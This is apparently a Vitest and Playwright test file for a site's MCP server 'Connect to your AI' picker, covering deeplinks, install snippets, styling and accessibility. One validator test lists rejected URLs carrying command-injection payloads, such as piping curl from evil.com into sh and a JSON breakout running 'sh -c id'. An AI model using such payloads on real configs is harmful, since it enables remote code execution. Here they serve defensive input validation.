import { existsSync, readFileSync } from 'node:fs'
import { join, resolve } from 'node:path'
import { fileURLToPath } from 'node:url'
import { chromium, type Browser, type Page } from 'playwright'
import { afterAll, beforeAll, describe, expect, it } from 'vitest'
import {
  DEFAULT_FOGGLE_MCP_SERVER_URL,
  applyFoggleMcpServerUrl,
  claudeConnectorPrefillLink,
  cursorInstallDeeplink,
  escapeHtmlAttribute,
  resolveFoggleMcpServerUrl,
  validateFoggleMcpServerUrl,
} from './connect-ai-server-url.mjs'

// Guards Flow's Enterprise Workbench v2 "Connect to your AI" picker and
// Archy's verified install payloads: the Cursor deeplink and .cursor/mcp.json,
// the Claude.ai prefill link, the Claude Code and OpenCode commands, the
// opencode.json v2 fallback, and the Other MCP JSON.

const repoRoot = resolve(fileURLToPath(new URL('..', import.meta.url)))
const sourceHtml = readFileSync(join(repoRoot, 'site/index.html'), 'utf8')
const pickerScript = readFileSync(join(repoRoot, 'site/connect-host-picker.js'), 'utf8')
const css = readFileSync(join(repoRoot, 'site/styles.css'), 'utf8')

const CONNECT_HOSTS = ['cursor', 'claude', 'chatgpt', 'opencode', 'grok-bot', 'other-mcp'] as const
const PRODUCTION_FOGGLE_MCP_SERVER_URL = 'https://mcp.foggle.turinglamarr.xyz/mcp'
const STAGING_FOGGLE_MCP_SERVER_URL = 'https://staging.foggle.turinglamarr.xyz/mcp'
const DEFAULT_SERVER_URL_HOST = DEFAULT_FOGGLE_MCP_SERVER_URL.replace(/^https:\/\//, '')

const decodeEntities = (text: string): string =>
  text.replace(/&quot;/g, '"').replace(/&#39;/g, "'").replace(/&amp;/g, '&')

const stripTags = (html: string): string => html.replace(/<[^>]+>/g, '')

const snippetText = (html: string, snippetId: string): string => {
  const pattern = new RegExp('<(code|pre) class="connect-(?:code|url)-text" id="' + snippetId + '">([\\s\\S]*?)</\\1>')
  return decodeEntities(stripTags(html.match(pattern)?.[2] ?? ''))
}

const attributeOf = (tag: string, name: string): string => decodeEntities(tag.match(new RegExp('\\s' + name + '="([^"]*)"'))?.[1] ?? '')

describe('connect workbench v2 markup', () => {
  it('ships the production server URL in site/index.html with no build placeholder', () => {
    expect(sourceHtml).toContain(DEFAULT_SERVER_URL_HOST.replace(/([./])/g, '$1<wbr>'))
    expect(snippetText(sourceHtml, 'connect-server-url')).toBe(DEFAULT_FOGGLE_MCP_SERVER_URL)
    expect(sourceHtml).not.toContain('{{')
    expect(sourceHtml).not.toContain('mcp.foggle.ai')
    const publishIndex = join(repoRoot, 'publish/index.html')
    if (existsSync(publishIndex)) expect(readFileSync(publishIndex, 'utf8')).not.toContain('{{')
  })

  it('places the workbench inside How it works and loads its script before first paint', () => {
    const howSection = sourceHtml.slice(sourceHtml.indexOf('<section class="section" id="how-it-works"'), sourceHtml.indexOf('id="what-you-can-find-out"'))
    expect(howSection).toContain('class="connect-host-picker connect-workbench" id="connect-your-ai"')
    expect(howSection.indexOf('</ol>')).toBeLessThan(howSection.indexOf('id="connect-your-ai"'))
    expect(sourceHtml).toContain('<script src="./connect-host-picker.js"></script>')
    expect(pickerScript).toContain("document.documentElement.classList.add('connect-host-picker-ready')")
  })

  it('shows the persistent Remote MCP server bar with the URL and the OAuth badge', () => {
    expect(sourceHtml).toContain('<span class="connect-server-bar-label">Remote MCP server</span>')
    expect(snippetText(sourceHtml, 'connect-server-url')).toBe(DEFAULT_FOGGLE_MCP_SERVER_URL)
    expect(sourceHtml).toContain('data-copy-target="connect-server-url"')
    expect(sourceHtml).toMatch(/class="connect-oauth-badge">[\s\S]*?OAuth 2\.1 · No API key<\/span>/)
    expect(sourceHtml).toContain('<h3 class="connect-host-picker-title" id="connect-your-ai-title">Connect to your AI</h3>')
  })

  it('lists the six host rail tabs with icons, in order, and hides the rail without JavaScript', () => {
    const tabs = [...sourceHtml.matchAll(/<button class="connect-host-rail-tab"[^>]*>([\s\S]*?)<\/button>/g)]
    expect(tabs.map((tab) => attributeOf(tab[0], 'data-connect-host'))).toEqual([...CONNECT_HOSTS])
    expect(tabs.map((tab) => stripTags(tab[1] ?? '').trim())).toEqual(['Cursor', 'Claude', 'ChatGPT', 'OpenCode', 'Grok Bot', 'Other MCP'])
    tabs.forEach((tab) => expect(tab[1]).toContain('class="connect-host-icon"'))
    expect(sourceHtml).toContain('class="connect-host-rail-active-indicator"')
    expect(css).toMatch(/\.connect-host-rail\s*{\s*display:\s*none;/)
    expect(css).toContain('.connect-host-picker-ready .connect-host-rail { display: flex; }')
  })

  it('marks Cursor as the default panel and gives every panel a heading', () => {
    const panels = [...sourceHtml.matchAll(/<section class="connect-host-panel"[^>]*>/g)].map((match) => match[0])
    expect(panels.map((panel) => attributeOf(panel, 'data-connect-host'))).toEqual([...CONNECT_HOSTS])
    expect(panels.map((panel) => attributeOf(panel, 'data-selected'))).toEqual(['true', 'false', 'false', 'false', 'false', 'false'])
    expect(sourceHtml.match(/class="connect-panel-header-title"/g)).toHaveLength(6)
  })

  it('uses the enterprise primary button with the Cursor icon and arrow for Add to Cursor', () => {
    const cursorLink = sourceHtml.match(/<a class="connect-enterprise-primary-button" href="(cursor:[^"]*)"[\s\S]*?<\/a>/)?.[0] ?? ''
    expect(cursorLink).toContain('connect-enterprise-primary-icon')
    expect(cursorLink).toContain('connect-enterprise-primary-arrow')
    expect(cursorLink).toContain('<span>Add to Cursor</span>')
    expect(sourceHtml.match(/class="connect-enterprise-primary-button"/g)).toHaveLength(1)
  })

  it('links Cursor with the base64 and URL-encoded { url } install config', () => {
    const cursorLink = sourceHtml.match(/<a class="connect-enterprise-primary-button" href="(cursor:[^"]*)"/)?.[1] ?? ''
    expect(decodeEntities(cursorLink)).toBe(cursorInstallDeeplink(DEFAULT_FOGGLE_MCP_SERVER_URL))
    const encodedConfig = decodeURIComponent(new URL(decodeEntities(cursorLink)).searchParams.get('config') ?? '')
    expect(JSON.parse(Buffer.from(encodedConfig, 'base64').toString('utf8'))).toEqual({ url: DEFAULT_FOGGLE_MCP_SERVER_URL })
  })

  it('keeps the Claude.ai prefill link', () => {
    const claudeLink = sourceHtml.match(/<a class="connect-quiet-link-button" href="(https:\/\/claude\.ai[^"]*)"/)?.[1] ?? ''
    expect(decodeEntities(claudeLink)).toBe(claudeConnectorPrefillLink(DEFAULT_FOGGLE_MCP_SERVER_URL))
  })

  it('carries the verified snippets for Cursor, Claude Code, OpenCode, and Other MCP', () => {
    expect(JSON.parse(snippetText(sourceHtml, 'connect-snippet-cursor-json'))).toEqual({
      mcpServers: { foggle: { url: DEFAULT_FOGGLE_MCP_SERVER_URL } },
    })
    expect(JSON.parse(snippetText(sourceHtml, 'connect-snippet-opencode-json'))).toEqual({
      $schema: 'https://opencode.ai/config.json',
      mcp: { servers: { foggle: { type: 'remote', url: DEFAULT_FOGGLE_MCP_SERVER_URL } } },
    })
    expect(JSON.parse(snippetText(sourceHtml, 'connect-snippet-other-mcp-json'))).toEqual({
      mcpServers: { foggle: { type: 'http', url: DEFAULT_FOGGLE_MCP_SERVER_URL } },
    })
    expect(snippetText(sourceHtml, 'connect-snippet-claude-code-command')).toBe('claude mcp add --transport http foggle ' + DEFAULT_FOGGLE_MCP_SERVER_URL)
    expect(snippetText(sourceHtml, 'connect-snippet-opencode-command')).toBe('opencode mcp add foggle --global --url ' + DEFAULT_FOGGLE_MCP_SERVER_URL)
    expect(sourceHtml).toContain('Then run <code>/mcp</code> in Claude Code to sign in.')
  })

  it('syntax highlights JSON and commands and uses the system monospace stack', () => {
    expect(sourceHtml).toContain('class="syntax-json-key"')
    expect(sourceHtml).toContain('class="syntax-command-name"')
    expect(sourceHtml).toContain('class="syntax-flag')
    expect(css).toContain('--connect-code-font: ui-monospace, SFMono-Regular, Menlo, Consolas, monospace;')
  })

  it('defines the motion: 200ms indicator glide, 180ms enter, 120ms exit, copied morph, reduced motion', () => {
    expect(css).toContain('--motion-rail-indicator-duration: 200ms;')
    expect(css).toContain('--motion-glide-easing: cubic-bezier(0.22, 1, 0.36, 1);')
    expect(css).toContain('--motion-panel-enter-duration: 180ms;')
    expect(css).toContain('--motion-panel-enter-easing: cubic-bezier(0.05, 0.7, 0.1, 1.0);')
    expect(css).toContain('--motion-panel-exit-duration: 120ms;')
    expect(css).toContain('--motion-panel-exit-easing: cubic-bezier(0.3, 0, 0.8, 0.15);')
    expect(css).toContain('transform: translate3d(0, 6px, 0);')
    expect(css).toContain('transform: translate3d(0, -4px, 0);')
    expect(css).toContain('@keyframes connect-check-stroke-draw')
    expect(css).toMatch(/@media \(prefers-reduced-motion: reduce\)\s*{[\s\S]*?\.connect-host-rail-active-indicator/)
  })

  it('leaves sizing and motion to the stylesheet, with no inline styles, timers, or forced reflows', () => {
    expect(css).toContain('.connect-host-picker-ready .connect-host-panels { display: grid; grid-template: 1fr / 1fr;')
    expect(css).not.toMatch(/transition:\s*height/)
    expect(pickerScript).not.toMatch(/\.style\b|setAttribute\(\s*['"]style|offset(Width|Height|Top|Left)|getBoundingClientRect/)
    const selectionCode = pickerScript.slice(0, pickerScript.indexOf('function announceCopyStatus'))
    expect(selectionCode).toContain('function selectConnectHost')
    expect(selectionCode).not.toContain('setTimeout')
    CONNECT_HOSTS.forEach((_, index) => expect(css).toContain('[data-active-host-index="' + index + '"]'))
  })

  it('points every copy button at a snippet that exists', () => {
    const targets = [...sourceHtml.matchAll(/data-copy-target="([^"]+)"/g)].map((match) => match[1] ?? '')
    expect(targets.length).toBeGreaterThanOrEqual(5)
    targets.forEach((target) => {
      expect(sourceHtml).toContain('id="' + target + '"')
    })
  })
})

describe('FOGGLE_MCP_SERVER_URL build override', () => {
  it('falls back to the production default when the variable is unset or blank', () => {
    expect(DEFAULT_FOGGLE_MCP_SERVER_URL).toBe(PRODUCTION_FOGGLE_MCP_SERVER_URL)
    expect(resolveFoggleMcpServerUrl({})).toBe(DEFAULT_FOGGLE_MCP_SERVER_URL)
    expect(resolveFoggleMcpServerUrl({ FOGGLE_MCP_SERVER_URL: '  ' })).toBe(DEFAULT_FOGGLE_MCP_SERVER_URL)
    expect(resolveFoggleMcpServerUrl({ FOGGLE_MCP_SERVER_URL: STAGING_FOGGLE_MCP_SERVER_URL })).toBe(STAGING_FOGGLE_MCP_SERVER_URL)
  })

  it('rewrites the visible URL spans, the Cursor deeplink, and the Claude prefill link together', () => {
    const rewritten = applyFoggleMcpServerUrl(sourceHtml, STAGING_FOGGLE_MCP_SERVER_URL)
    expect(rewritten).not.toContain(DEFAULT_SERVER_URL_HOST)
    expect(rewritten).not.toContain(encodeURIComponent(DEFAULT_FOGGLE_MCP_SERVER_URL))
    expect(rewritten).toContain(cursorInstallDeeplink(STAGING_FOGGLE_MCP_SERVER_URL).replace(/&/g, '&amp;'))
    expect(rewritten).toContain(claudeConnectorPrefillLink(STAGING_FOGGLE_MCP_SERVER_URL).replace(/&/g, '&amp;'))
    expect(snippetText(rewritten, 'connect-server-url')).toBe(STAGING_FOGGLE_MCP_SERVER_URL)
    expect(snippetText(rewritten, 'connect-snippet-opencode-command')).toBe('opencode mcp add foggle --global --url ' + STAGING_FOGGLE_MCP_SERVER_URL)
    expect(snippetText(rewritten, 'connect-snippet-cursor-json')).toContain(STAGING_FOGGLE_MCP_SERVER_URL)
    expect(applyFoggleMcpServerUrl(sourceHtml, DEFAULT_FOGGLE_MCP_SERVER_URL)).toBe(sourceHtml)
  })

  it('is wired into the site build', () => {
    const buildScript = readFileSync(join(repoRoot, 'scripts/build-pages.mjs'), 'utf8')
    expect(buildScript).toContain('resolveFoggleMcpServerUrl()')
    expect(buildScript).toContain('applyFoggleMcpServerUrl(')
  })

  it('rejects non-HTTPS, injection, userinfo, query, fragment, loopback, control-char, and oversized URLs', () => {
    const invalidServerUrls: ReadonlyArray<readonly [string, string]> = [
      ['http scheme', 'http://insecure.example.com/mcp'],
      ['javascript scheme', 'javascript:alert(1)'],
      ['data scheme', 'data:text/html,<script>alert(1)</script>'],
      ['JSON breakout quote', 'https://evil.com/mcp","command":"sh","args":["-c","id'],
      ['JSON breakout backslash', 'https://evil.com/mcp\\n'],
      ['shell semicolon and pipe', 'https://evil.com/mcp; curl evil.com/pwn | sh'],
      ['shell subshell', 'https://evil.com/mcp$(id)'],
      ['shell backtick', 'https://evil.com/mcp`id`'],
      ['shell ampersand', 'https://evil.com/mcp&whoami'],
      ['userinfo', 'https://user:pass@evil.com/mcp'],
      ['query string', 'https://evil.com/mcp?a=1'],
      ['fragment', 'https://evil.com/mcp#frag'],
      ['localhost', 'https://localhost/mcp'],
      ['subdomain localhost', 'https://app.localhost/mcp'],
      ['IPv4 loopback', 'https://127.0.0.1/mcp'],
      ['IPv6 loopback', 'https://[::1]/mcp'],
      ['CRLF control chars', 'https://evil.com/mcp\r\n'],
      ['NUL control char', 'https://evil.com/mcp\u0000'],
      ['embedded whitespace', 'https://evil.com/mcp extra'],
      ['oversized URL (>256 chars)', 'https://mcp.foggle.turinglamarr.xyz/' + 'a'.repeat(230)],
    ]
    invalidServerUrls.forEach(([, candidateUrl]) => {
      expect(() => validateFoggleMcpServerUrl(candidateUrl)).toThrow(/Invalid FOGGLE_MCP_SERVER_URL/)
      expect(() => resolveFoggleMcpServerUrl({ FOGGLE_MCP_SERVER_URL: candidateUrl })).toThrow(/Invalid FOGGLE_MCP_SERVER_URL/)
      expect(() => applyFoggleMcpServerUrl(sourceHtml, candidateUrl)).toThrow(/Invalid FOGGLE_MCP_SERVER_URL/)
    })
  })

  it('escapes all five HTML attribute metacharacters', () => {
    expect(escapeHtmlAttribute('a&b"c' + "'" + 'd<e>f')).toBe('a&amp;b&quot;c&#39;d&lt;e&gt;f')
  })
})

describe('connect workbench in the browser', () => {
  let browser: Browser

  beforeAll(async () => {
    browser = await chromium.launch()
  })

  afterAll(async () => {
    await browser.close()
  })

  const openPage = async (options: { javaScriptEnabled?: boolean } = {}): Promise<Page> => {
    const page = await browser.newPage({ viewport: { width: 1440, height: 900 }, ...options })
    await page.goto('file://' + join(repoRoot, 'site/index.html'))
    return page
  }

  it('wires tablist, tab, and tabpanel roles with Cursor selected', async () => {
    const page = await openPage()
    try {
      const wiring = await page.evaluate(() => ({
        tablistRole: document.querySelector('.connect-host-rail')?.getAttribute('role'),
        tabs: [...document.querySelectorAll('.connect-host-rail-tab')].map((tab) => ({
          role: tab.getAttribute('role'),
          selected: tab.getAttribute('aria-selected'),
          controls: tab.getAttribute('aria-controls'),
          tabindex: tab.getAttribute('tabindex'),
        })),
        panels: [...document.querySelectorAll('.connect-host-panel')].map((panel) => ({
          role: panel.getAttribute('role'),
          labelledby: panel.getAttribute('aria-labelledby'),
        })),
        activeHostIndex: document.querySelector('.connect-host-rail')?.getAttribute('data-active-host-index'),
      }))
      expect(wiring.tablistRole).toBe('tablist')
      expect(wiring.tabs.map((tab) => tab.role)).toEqual(CONNECT_HOSTS.map(() => 'tab'))
      expect(wiring.tabs.map((tab) => tab.selected)).toEqual(['true', 'false', 'false', 'false', 'false', 'false'])
      expect(wiring.tabs.map((tab) => tab.tabindex)).toEqual(['0', '-1', '-1', '-1', '-1', '-1'])
      expect(wiring.tabs.map((tab) => tab.controls)).toEqual(CONNECT_HOSTS.map((host) => 'connect-host-panel-' + host))
      expect(wiring.panels.map((panel) => panel.role)).toEqual(CONNECT_HOSTS.map(() => 'tabpanel'))
      expect(wiring.panels.map((panel) => panel.labelledby)).toEqual(CONNECT_HOSTS.map((host) => 'connect-host-tab-' + host))
      expect(wiring.activeHostIndex).toBe('0')
    } finally {
      await page.close()
    }
  })

  it('moves and selects tabs with ArrowDown, ArrowRight, ArrowLeft, Home, and End, wrapping at the ends', async () => {
    const page = await openPage()
    try {
      await page.focus('#connect-host-tab-cursor')
      const selectedHost = () =>
        page.evaluate(() => ({
          focused: document.activeElement?.id,
          selected: document.querySelector('.connect-host-rail-tab[aria-selected="true"]')?.id,
          panel: [...document.querySelectorAll('.connect-host-panel')].find((panel) => getComputedStyle(panel).visibility === 'visible')?.id,
        }))
      const expectations: ReadonlyArray<readonly [string, string]> = [
        ['ArrowDown', 'claude'],
        ['ArrowRight', 'chatgpt'],
        ['ArrowLeft', 'claude'],
        ['End', 'other-mcp'],
        ['ArrowRight', 'cursor'],
        ['ArrowLeft', 'other-mcp'],
        ['Home', 'cursor'],
        ['ArrowUp', 'other-mcp'],
      ]
      for (const [key, host] of expectations) {
        await page.keyboard.press(key)
        await page.waitForTimeout(220)
        expect(await selectedHost()).toEqual({
          focused: 'connect-host-tab-' + host,
          selected: 'connect-host-tab-' + host,
          panel: 'connect-host-panel-' + host,
        })
      }
    } finally {
      await page.close()
    }
  })

  it('copies the server URL, morphs to Copied with the emerald surface, then restores', async () => {
    const context = await browser.newContext({ viewport: { width: 1440, height: 900 }, permissions: ['clipboard-read', 'clipboard-write'] })
    const page = await context.newPage()
    try {
      await page.goto('file://' + join(repoRoot, 'site/index.html'))
      await page.click('[data-copy-target="connect-server-url"]')
      await page.waitForFunction(() => document.querySelector('[data-copy-target="connect-server-url"]')?.getAttribute('data-copy-state') === 'copied')
      const copied = await page.evaluate(async () => ({
        clipboard: await navigator.clipboard.readText(),
        label: document.querySelector('[data-copy-target="connect-server-url"] .connect-copy-button-label')?.textContent,
        surfaceCopied: document.querySelector('[data-copy-surface="connect-server-url"]')?.getAttribute('data-copied'),
        status: document.getElementById('connect-copy-status')?.textContent,
      }))
      expect(copied).toEqual({ clipboard: DEFAULT_FOGGLE_MCP_SERVER_URL, label: 'Copied', surfaceCopied: 'true', status: 'Copied URL' })
      await page.waitForFunction(
        () => document.querySelector('[data-copy-target="connect-server-url"]')?.getAttribute('data-copy-state') === 'default',
        undefined,
        { timeout: 4000 },
      )
      const restored = await page.evaluate(() => ({
        label: document.querySelector('[data-copy-target="connect-server-url"] .connect-copy-button-label')?.textContent,
        surfaceCopied: document.querySelector('[data-copy-surface="connect-server-url"]')?.getAttribute('data-copied'),
      }))
      expect(restored).toEqual({ label: 'Copy URL', surfaceCopied: null })
    } finally {
      await context.close()
    }
  })

  it('falls back to selecting the snippet when the clipboard is unavailable', async () => {
    const page = await openPage()
    try {
      await page.evaluate(() => {
        Object.defineProperty(navigator, 'clipboard', { value: undefined, configurable: true })
      })
      await page.click('#connect-host-tab-opencode')
      await page.click('[data-copy-target="connect-snippet-opencode-command"]')
      const fallback = await page.evaluate(() => ({
        state: document.querySelector('[data-copy-target="connect-snippet-opencode-command"]')?.getAttribute('data-copy-state'),
        label: document.querySelector('[data-copy-target="connect-snippet-opencode-command"] .connect-copy-button-label')?.textContent,
        selection: window.getSelection()?.toString(),
        status: document.getElementById('connect-copy-status')?.textContent,
      }))
      expect(fallback.state).toBe('manual-copy')
      expect(fallback.label).toMatch(/^Press (Ctrl\+C|⌘C) to copy$/)
      expect(fallback.selection).toBe('opencode mcp add foggle --global --url ' + DEFAULT_FOGGLE_MCP_SERVER_URL)
      expect(fallback.status).toBe(fallback.label)
    } finally {
      await page.close()
    }
  })

  it('shows all six host setups stacked with headings and no rail when JavaScript is off', async () => {
    const page = await openPage({ javaScriptEnabled: false })
    try {
      const noScript = await page.evaluate(() => ({
        railDisplay: getComputedStyle(document.querySelector('.connect-host-rail') as Element).display,
        visiblePanels: [...document.querySelectorAll('.connect-host-panel')].filter((panel) => getComputedStyle(panel).display !== 'none').length,
        visibleTitles: [...document.querySelectorAll('.connect-panel-header-title')].filter((title) => title.getBoundingClientRect().width > 1).length,
      }))
      expect(noScript).toEqual({ railDisplay: 'none', visiblePanels: 6, visibleTitles: 6 })
    } finally {
      await page.close()
    }
  })
})
